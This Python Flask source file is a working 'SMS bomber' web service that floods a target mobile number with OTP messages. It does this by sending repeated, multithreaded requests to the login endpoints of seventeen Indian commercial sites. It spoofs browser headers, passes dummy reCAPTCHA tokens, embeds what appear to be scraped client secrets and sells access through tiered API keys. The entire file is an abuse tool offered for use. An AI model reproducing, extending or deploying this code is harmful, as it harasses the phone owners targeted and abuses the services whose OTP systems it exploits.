from flask import Flask, request, jsonify
import requests
import json
import time
import uuid
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed
import os

app = Flask(__name__)

CREDIT = "@BRONX_ULTRA"
DEVELOPER = "@BRONX_ULTRA"

# ============ 🔐 KEY DATABASE ============
KEYS_DB = {
    "demo1": {
        "expiry": "2099-12-31",
        "type": "Demo",
        "limit": 10,
        "daily_usage": {}
    },
    "primum11": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Premium",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond22": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond33": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond44": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    }
}

def verify_key(key):
    if not key:
        return {"valid": False, "error": "🔑 API Key required!"}
    if key not in KEYS_DB:
        return {"valid": False, "error": "❌ Invalid API Key!"}
    
    key_data = KEYS_DB[key]
    expiry_date = datetime.strptime(key_data['expiry'], '%Y-%m-%d')
    
    if datetime.now() > expiry_date:
        return {"valid": False, "error": "⏰ Key expired!"}
    
    if key_data['limit'] != "unlimited":
        today = datetime.now().strftime('%Y-%m-%d')
        if today not in key_data['daily_usage']:
            key_data['daily_usage'][today] = 0
        if key_data['daily_usage'][today] >= key_data['limit']:
            return {"valid": False, "error": f"📊 Daily limit ({key_data['limit']}) reached!"}
        key_data['daily_usage'][today] += 1
    
    return {"valid": True, "type": key_data['type']}


# ============ 🚀 ALL 16 BOMBER APIs ============
def api_shoppersstop(number):
    try:
        url = "https://api-v1.shoppersstop.com/v2/olg/sendOTP"
        payload = {"mobile": number, "type": "SIGNIN_WITH_MOBILE"}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json",
            'origin': "https://www.shoppersstop.com",
            'referer': "https://www.shoppersstop.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "ShoppersStop", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "ShoppersStop", "status": "failed"}

def api_lifestyle(number):
    try:
        url = "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP"
        payload = json.dumps({"signInMobile": f"+91{number}"})
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'content-type': "application/json;",
            'origin': "https://www.lifestylestores.com",
            'referer': "https://www.lifestylestores.com/in/en/"
        }
        r = requests.post(url, data=payload, headers=headers, timeout=15)
        return {"api": "Lifestyle", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Lifestyle", "status": "failed"}

def api_pantaloons(number):
    try:
        url = "https://apigateway.pantaloons.com/common/sendOTP"
        payload = {
            "brand": "pantaloons", "validateHash": False, "utmSource": "-1",
            "version": 3.4, "deviceType": "mobile", "fcmToken": "111",
            "mobile": number, "mode": "verify", "cartId": 0, "customerId": 0,
            "sliderSource": "-1", "cartOperation": "add",
            "deviceId": str(uuid.uuid4()), "deviceToken": str(uuid.uuid4()).replace('-',''),
            "sessionId": str(uuid.uuid4()).replace('-',''),
            "hash": "d3f2f0c8c92e3867d2e6ac264837a44d"
        }
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json", 'source': "mobile",
            'origin': "https://www.pantaloons.com", 'referer': "https://www.pantaloons.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Pantaloons", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Pantaloons", "status": "failed"}

def api_carwale(number):
    try:
        url = "https://www.carwale.com/api/user/login/otp-request/"
        payload = {"mobileNo": number, "sourceModule": 14}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'serverdomain': "CarWale", 'content-type': "application/json;charset=UTF-8",
            'origin': "https://www.carwale.com", 'referer': "https://www.carwale.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "CarWale", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "CarWale", "status": "failed"}

def api_spinny(number):
    try:
        url = "https://api.spinny.com/api/c/user/otp-request/v6/"
        payload = {
            "contact_number": number, "whatsapp": False, "code_len": 4,
            "g-recaptcha-response": "test", "g-recaptcha-version": "v3", "expected_action": "login"
        }
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json", 'platform': "mweb_android",
            'origin': "https://www.spinny.com", 'referer': "https://www.spinny.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Spinny", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Spinny", "status": "failed"}

def api_maruti_truevalue(number):
    try:
        url = "https://www.marutisuzukitruevalue.com/app-service/api/v1/authenticate/send/otp"
        payload = {"mobile": number}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json",
            'origin': "https://www.marutisuzukitruevalue.com",
            'referer': "https://www.marutisuzukitruevalue.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Maruti TrueValue", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Maruti TrueValue", "status": "failed"}

def api_autocar(number):
    try:
        url = "https://api.autocarindia.com/send-otp/"
        payload = {"mobile_number": number, "otp_type": "login"}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json",
            'origin': "https://www.autocarindia.com", 'referer': "https://www.autocarindia.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "AutoCar India", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "AutoCar India", "status": "failed"}

def api_cars24(number):
    try:
        url = "https://auth.cars24.com/oauth2/otp/generate"
        payload = {
            "flow_token": str(uuid.uuid4()).replace('-','') + str(uuid.uuid4()).replace('-',''),
            "method_id": "PHONE_OTP",
            "identifier": f"+91{number}"
        }
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json",
            'x-device-id': str(uuid.uuid4()),
            'x-client-id': "client_GigJNyUs3BDhksqFgNeT_w",
            'origin': "https://www.cars24.com", 'referer': "https://www.cars24.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Cars24", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Cars24", "status": "failed"}

def api_hindustantimes(number):
    try:
        url = "https://accounts.hindustantimes.com/v2/mobile/otp"
        payload = {"cellNumber": f"91{number}", "referrer": "ha", "authorization": "test"}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json", 'x-platform': "WEB",
            'origin': "https://accounts.hindustantimes.com",
            'referer': "https://accounts.hindustantimes.com/?ref=HA"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Hindustan Times", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Hindustan Times", "status": "failed"}

def api_parkplus(number):
    try:
        url = "https://user-service.parkplus.io/api/v1/user/b2c/otp/send/"
        payload = {"phone_number": number}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'app-name': "Park+ PWA", 'package-name': "web.pwa",
            'content-type': "application/json;charset=UTF-8", 'platform': "web",
            'client-id': "8186c1be-660f-428c-93a7-6480c2d8af66",
            'client-secret': "hjjh0uw8c3j7vw5jgba8",
            'origin': "https://parkplus.io", 'referer': "https://parkplus.io/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Park+", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Park+", "status": "failed"}

def api_carandbike(number):
    try:
        url = "https://www.carandbike.com/my-account"
        payload = {
            '_1_LeadForm[mobile]': number,
            '_1_LeadForm[id_source]': '100',
            '_1_LeadForm[id_city]': '877',
            '_1_LeadForm[step]': '1',
            '_1_LeadForm[id_form_type]': '35',
            '_1_LeadForm[user_agreement]': '1',
            '0': '[{"microservice":"API","url":"/api/user/register/submit-lead-form","method":"POST","body":"$K1"}]'
        }
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Accept': "text/x-component", 'next-action': "test",
            'origin': "https://www.carandbike.com", 'referer': "https://www.carandbike.com/my-account"
        }
        r = requests.post(url, data=payload, headers=headers, timeout=15)
        return {"api": "CarAndBike", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "CarAndBike", "status": "failed"}

def api_limeroad(number):
    try:
        url = "https://www.limeroad.com/auth/resend_otp"
        payload = {"user_id": number, "ruid": str(uuid.uuid4())}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json",
            'origin': "https://www.limeroad.com", 'referer': "https://www.limeroad.com/auth/login"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Limeroad", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Limeroad", "status": "failed"}

def api_bigbasket(number):
    try:
        url = "https://www.bigbasket.com/member-tdl/v3/member/otp"
        payload = {"identifier": number, "referrer": "unified_login", "recaptchaToken": "test"}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json", 'x-caller': "Monster-SVC",
            'x-channel': "BB-PWA", 'x-entry-context': "bbnow",
            'origin': "https://www.bigbasket.com", 'referer': "https://www.bigbasket.com"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "BigBasket", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "BigBasket", "status": "failed"}

def api_zepto(number):
    try:
        url = "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/"
        payload = {"mobileNumber": number, "countryCode": "+91"}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'content-type': "application/json; charset=UTF-8", 'platform': "WEB",
            'origin': "https://www.zepto.com", 'referer': "https://www.zepto.com/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "Zepto", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Zepto", "status": "failed"}

def api_metroshoes(number):
    try:
        url = "https://cart.metroshoes.net/api/v1/customer/send-otp"
        payload = {'phone': number, 'reCaptchaToken': 'test'}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'origin': "https://www.metroshoes.com", 'referer': "https://www.metroshoes.com/"
        }
        r = requests.post(url, data=payload, headers=headers, timeout=15)
        return {"api": "Metro Shoes", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Metro Shoes", "status": "failed"}

def api_asianfootwears(number):
    try:
        url = "https://track-api.asianfootwears.com/api/v1/auth/phone/"
        params = {'mobile': number, 'platform': 'shiprocket'}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'origin': "https://www.asianfootwears.com", 'referer': "https://www.asianfootwears.com/"
        }
        r = requests.get(url, params=params, headers=headers, timeout=15)
        return {"api": "Asian Footwears", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "Asian Footwears", "status": "failed"}

def api_gokwik(number):
    try:
        url = "https://gkx.gokwik.co/v4/auth/otp/login/trigger"
        payload = {"phone": number, "country": "IN"}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
            'Content-Type': "application/json", 'gk-platform': "shopify",
            'origin': "https://pdp.gokwik.co", 'referer': "https://pdp.gokwik.co/"
        }
        r = requests.post(url, json=payload, headers=headers, timeout=15)
        return {"api": "GoKwik", "status": r.status_code, "response": r.text[:200]}
    except:
        return {"api": "GoKwik", "status": "failed"}


# ============ ALL APIs LIST ============
ALL_APIS = [
    api_shoppersstop, api_lifestyle, api_pantaloons,
    api_carwale, api_spinny, api_maruti_truevalue,
    api_autocar, api_cars24, api_hindustantimes,
    api_parkplus, api_carandbike, api_limeroad,
    api_bigbasket, api_zepto, api_metroshoes,
    api_asianfootwears, api_gokwik
]


@app.after_request
def add_cors(response):
    response.headers['Access-Control-Allow-Origin'] = '*'
    response.headers['Access-Control-Allow-Methods'] = 'GET, OPTIONS'
    response.headers['Access-Control-Allow-Headers'] = 'Content-Type'
    return response


# ============ HOME PAGE ============
@app.route('/')
def home():
    return f'''<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>BRONX SUPER BOMBER</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{background:#000a14;color:#d0d8f0;font-family:'Courier New',monospace;min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px}}
.card{{background:rgba(5,15,35,.95);border:2px solid rgba(255,0,85,.2);border-radius:20px;padding:30px;max-width:600px;width:100%;text-align:center}}
h1{{font-size:24px;background:linear-gradient(90deg,#ff0055,#ff8800);-webkit-background-clip:text;-webkit-text-fill-color:transparent}}
.box{{background:rgba(0,0,0,.6);border:1px solid rgba(255,0,85,.1);border-radius:12px;padding:15px;margin:12px 0;text-align:left}}
code{{color:#ff8800;font-size:11px;display:block;margin:8px 0;background:rgba(0,0,0,.5);padding:10px;border-radius:8px}}
input{{width:100%;padding:12px;background:rgba(0,0,0,.7);border:1px solid rgba(255,0,85,.2);border-radius:8px;color:#fff;font-size:14px;outline:none;margin:6px 0}}
input:focus{{border-color:#ff0055}}
button{{width:100%;padding:14px;background:linear-gradient(135deg,#ff0055,#cc0044);color:#fff;border:none;border-radius:10px;font-weight:700;cursor:pointer;font-size:14px;margin:8px 0}}
button:hover{{transform:scale(1.02);box-shadow:0 0 30px rgba(255,0,85,.4)}}
.result{{background:rgba(0,0,0,.7);border:1px solid rgba(255,136,0,.2);border-radius:10px;padding:15px;margin-top:15px;text-align:left;display:none;max-height:500px;overflow:auto}}
.result.show{{display:block}}
pre{{color:#ff8800;font-size:10px;white-space:pre-wrap}}
.loading{{color:#ffb400;animation:blink 1s infinite}}
@keyframes blink{{50%{{opacity:0.5}}}}
</style></head>
<body>
<div class="card">
<h1>💣 BRONX SUPER BOMBER</h1>
<p style="color:#888;font-size:11px;margin:10px 0">17 APIs • 1 Click • Mass Bombing</p>

<div class="box">
<p style="color:#ff0055;font-weight:700">🔑 API Key</p>
<input type="text" id="apiKey" placeholder="Enter your API key...">
</div>

<div class="box">
<p style="color:#ff8800;font-weight:700">📱 Mobile Number</p>
<input type="number" id="number" placeholder="9876543210">
</div>

<div class="box">
<p style="color:#ff0055;font-weight:700">🔢 Rounds (Per API)</p>
<input type="number" id="counter" value="1" min="1" max="50">
</div>

<button onclick="startBombing()">💣 START SUPER BOMBER</button>

<div class="result" id="result"><pre id="resultData"></pre></div>
<p style="color:#555;font-size:9px;margin-top:15px">{CREDIT} | 17 APIs Bomber</p>
</div>
<script>
async function startBombing(){{
var k=document.getElementById('apiKey').value.trim();if(!k)return alert('API Key required!');
var n=document.getElementById('number').value.trim();if(!n||n.length!=10)return alert('Valid 10 digit number!');
var c=document.getElementById('counter').value||'1';
var d=document.getElementById('result'),p=document.getElementById('resultData');
d.classList.add('show');p.className='loading';
p.textContent='💣 Starting SUPER BOMBER...\\n📱 '+n+'\\n🔄 '+c+' rounds per API\\n📡 17 APIs targetting...\\n⏳ Please wait...';
try{{
var r=await fetch('/bronx?key='+encodeURIComponent(k)+'&number='+n+'&counter='+c);
var j=await r.json();p.className='';p.style.color='#ff8800';p.textContent=JSON.stringify(j,null,2)
}}catch(e){{p.className='';p.style.color='#ff3366';p.textContent='Error: '+e.message}}
}}
</script>
</body></html>'''


# ============ 💣 MAIN BOMBER ENDPOINT ============
@app.route('/bronx')
def bronx_bomber():
    key = request.args.get('key', '').strip()
    
    key_check = verify_key(key)
    if not key_check['valid']:
        return jsonify({"success": False, "error": key_check['error'], "credit": CREDIT}), 401
    
    number = request.args.get('number', '').strip()
    counter = request.args.get('counter', '1').strip()
    
    if not number or not number.isdigit() or len(number) != 10:
        return jsonify({"success": False, "error": "Valid 10 digit number required!", "credit": CREDIT}), 400
    
    try:
        counter = max(1, min(int(counter), 50))
    except:
        counter = 1
    
    start_time = time.time()
    total_apis = len(ALL_APIS)
    total_requests = total_apis * counter
    
    results = {}
    success_count = 0
    failed_count = 0
    
    # Execute all APIs for each round
    all_tasks = []
    for round_num in range(counter):
        for api_func in ALL_APIS:
            all_tasks.append((round_num + 1, api_func))
    
    with ThreadPoolExecutor(max_workers=20) as executor:
        futures = {}
        for round_num, api_func in all_tasks:
            future = executor.submit(api_func, number)
            futures[future] = (round_num, api_func.__name__)
        
        for future in as_completed(futures):
            round_num, api_name = futures[future]
            try:
                result = future.result(timeout=20)
                key_name = f"round_{round_num}_{api_name}"
                results[key_name] = result
                if result.get('status') == 200 or result.get('status') == 201:
                    success_count += 1
                else:
                    failed_count += 1
            except:
                key_name = f"round_{round_num}_{api_name}"
                results[key_name] = {"api": api_name, "status": "timeout"}
                failed_count += 1
    
    elapsed = round(time.time() - start_time, 2)
    
    return jsonify({
        "success": True,
        "number": number,
        "total_apis": total_apis,
        "rounds": counter,
        "total_requests": total_requests,
        "successful": success_count,
        "failed": failed_count,
        "response_time_seconds": elapsed,
        "plan": key_check['type'],
        "results": results,
        "credit": CREDIT,
        "by": CREDIT
    })


# ============ HEALTH CHECK ============
@app.route('/health')
def health():
    return jsonify({
        "status": "✅ ONLINE",
        "version": "SUPER BOMBER v1.0",
        "total_apis": len(ALL_APIS),
        "endpoint": "/bronx?key=KEY&number=MOBILE&counter=ROUNDS",
        "credit": CREDIT
    })


@app.errorhandler(404)
def not_found(e):
    return jsonify({"error": "Not found", "home": "/", "credit": CREDIT}), 404


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    print(f"💣 BRONX SUPER BOMBER :{port} | {len(ALL_APIS)} APIs")
    app.run(host='0.0.0.0', port=port)
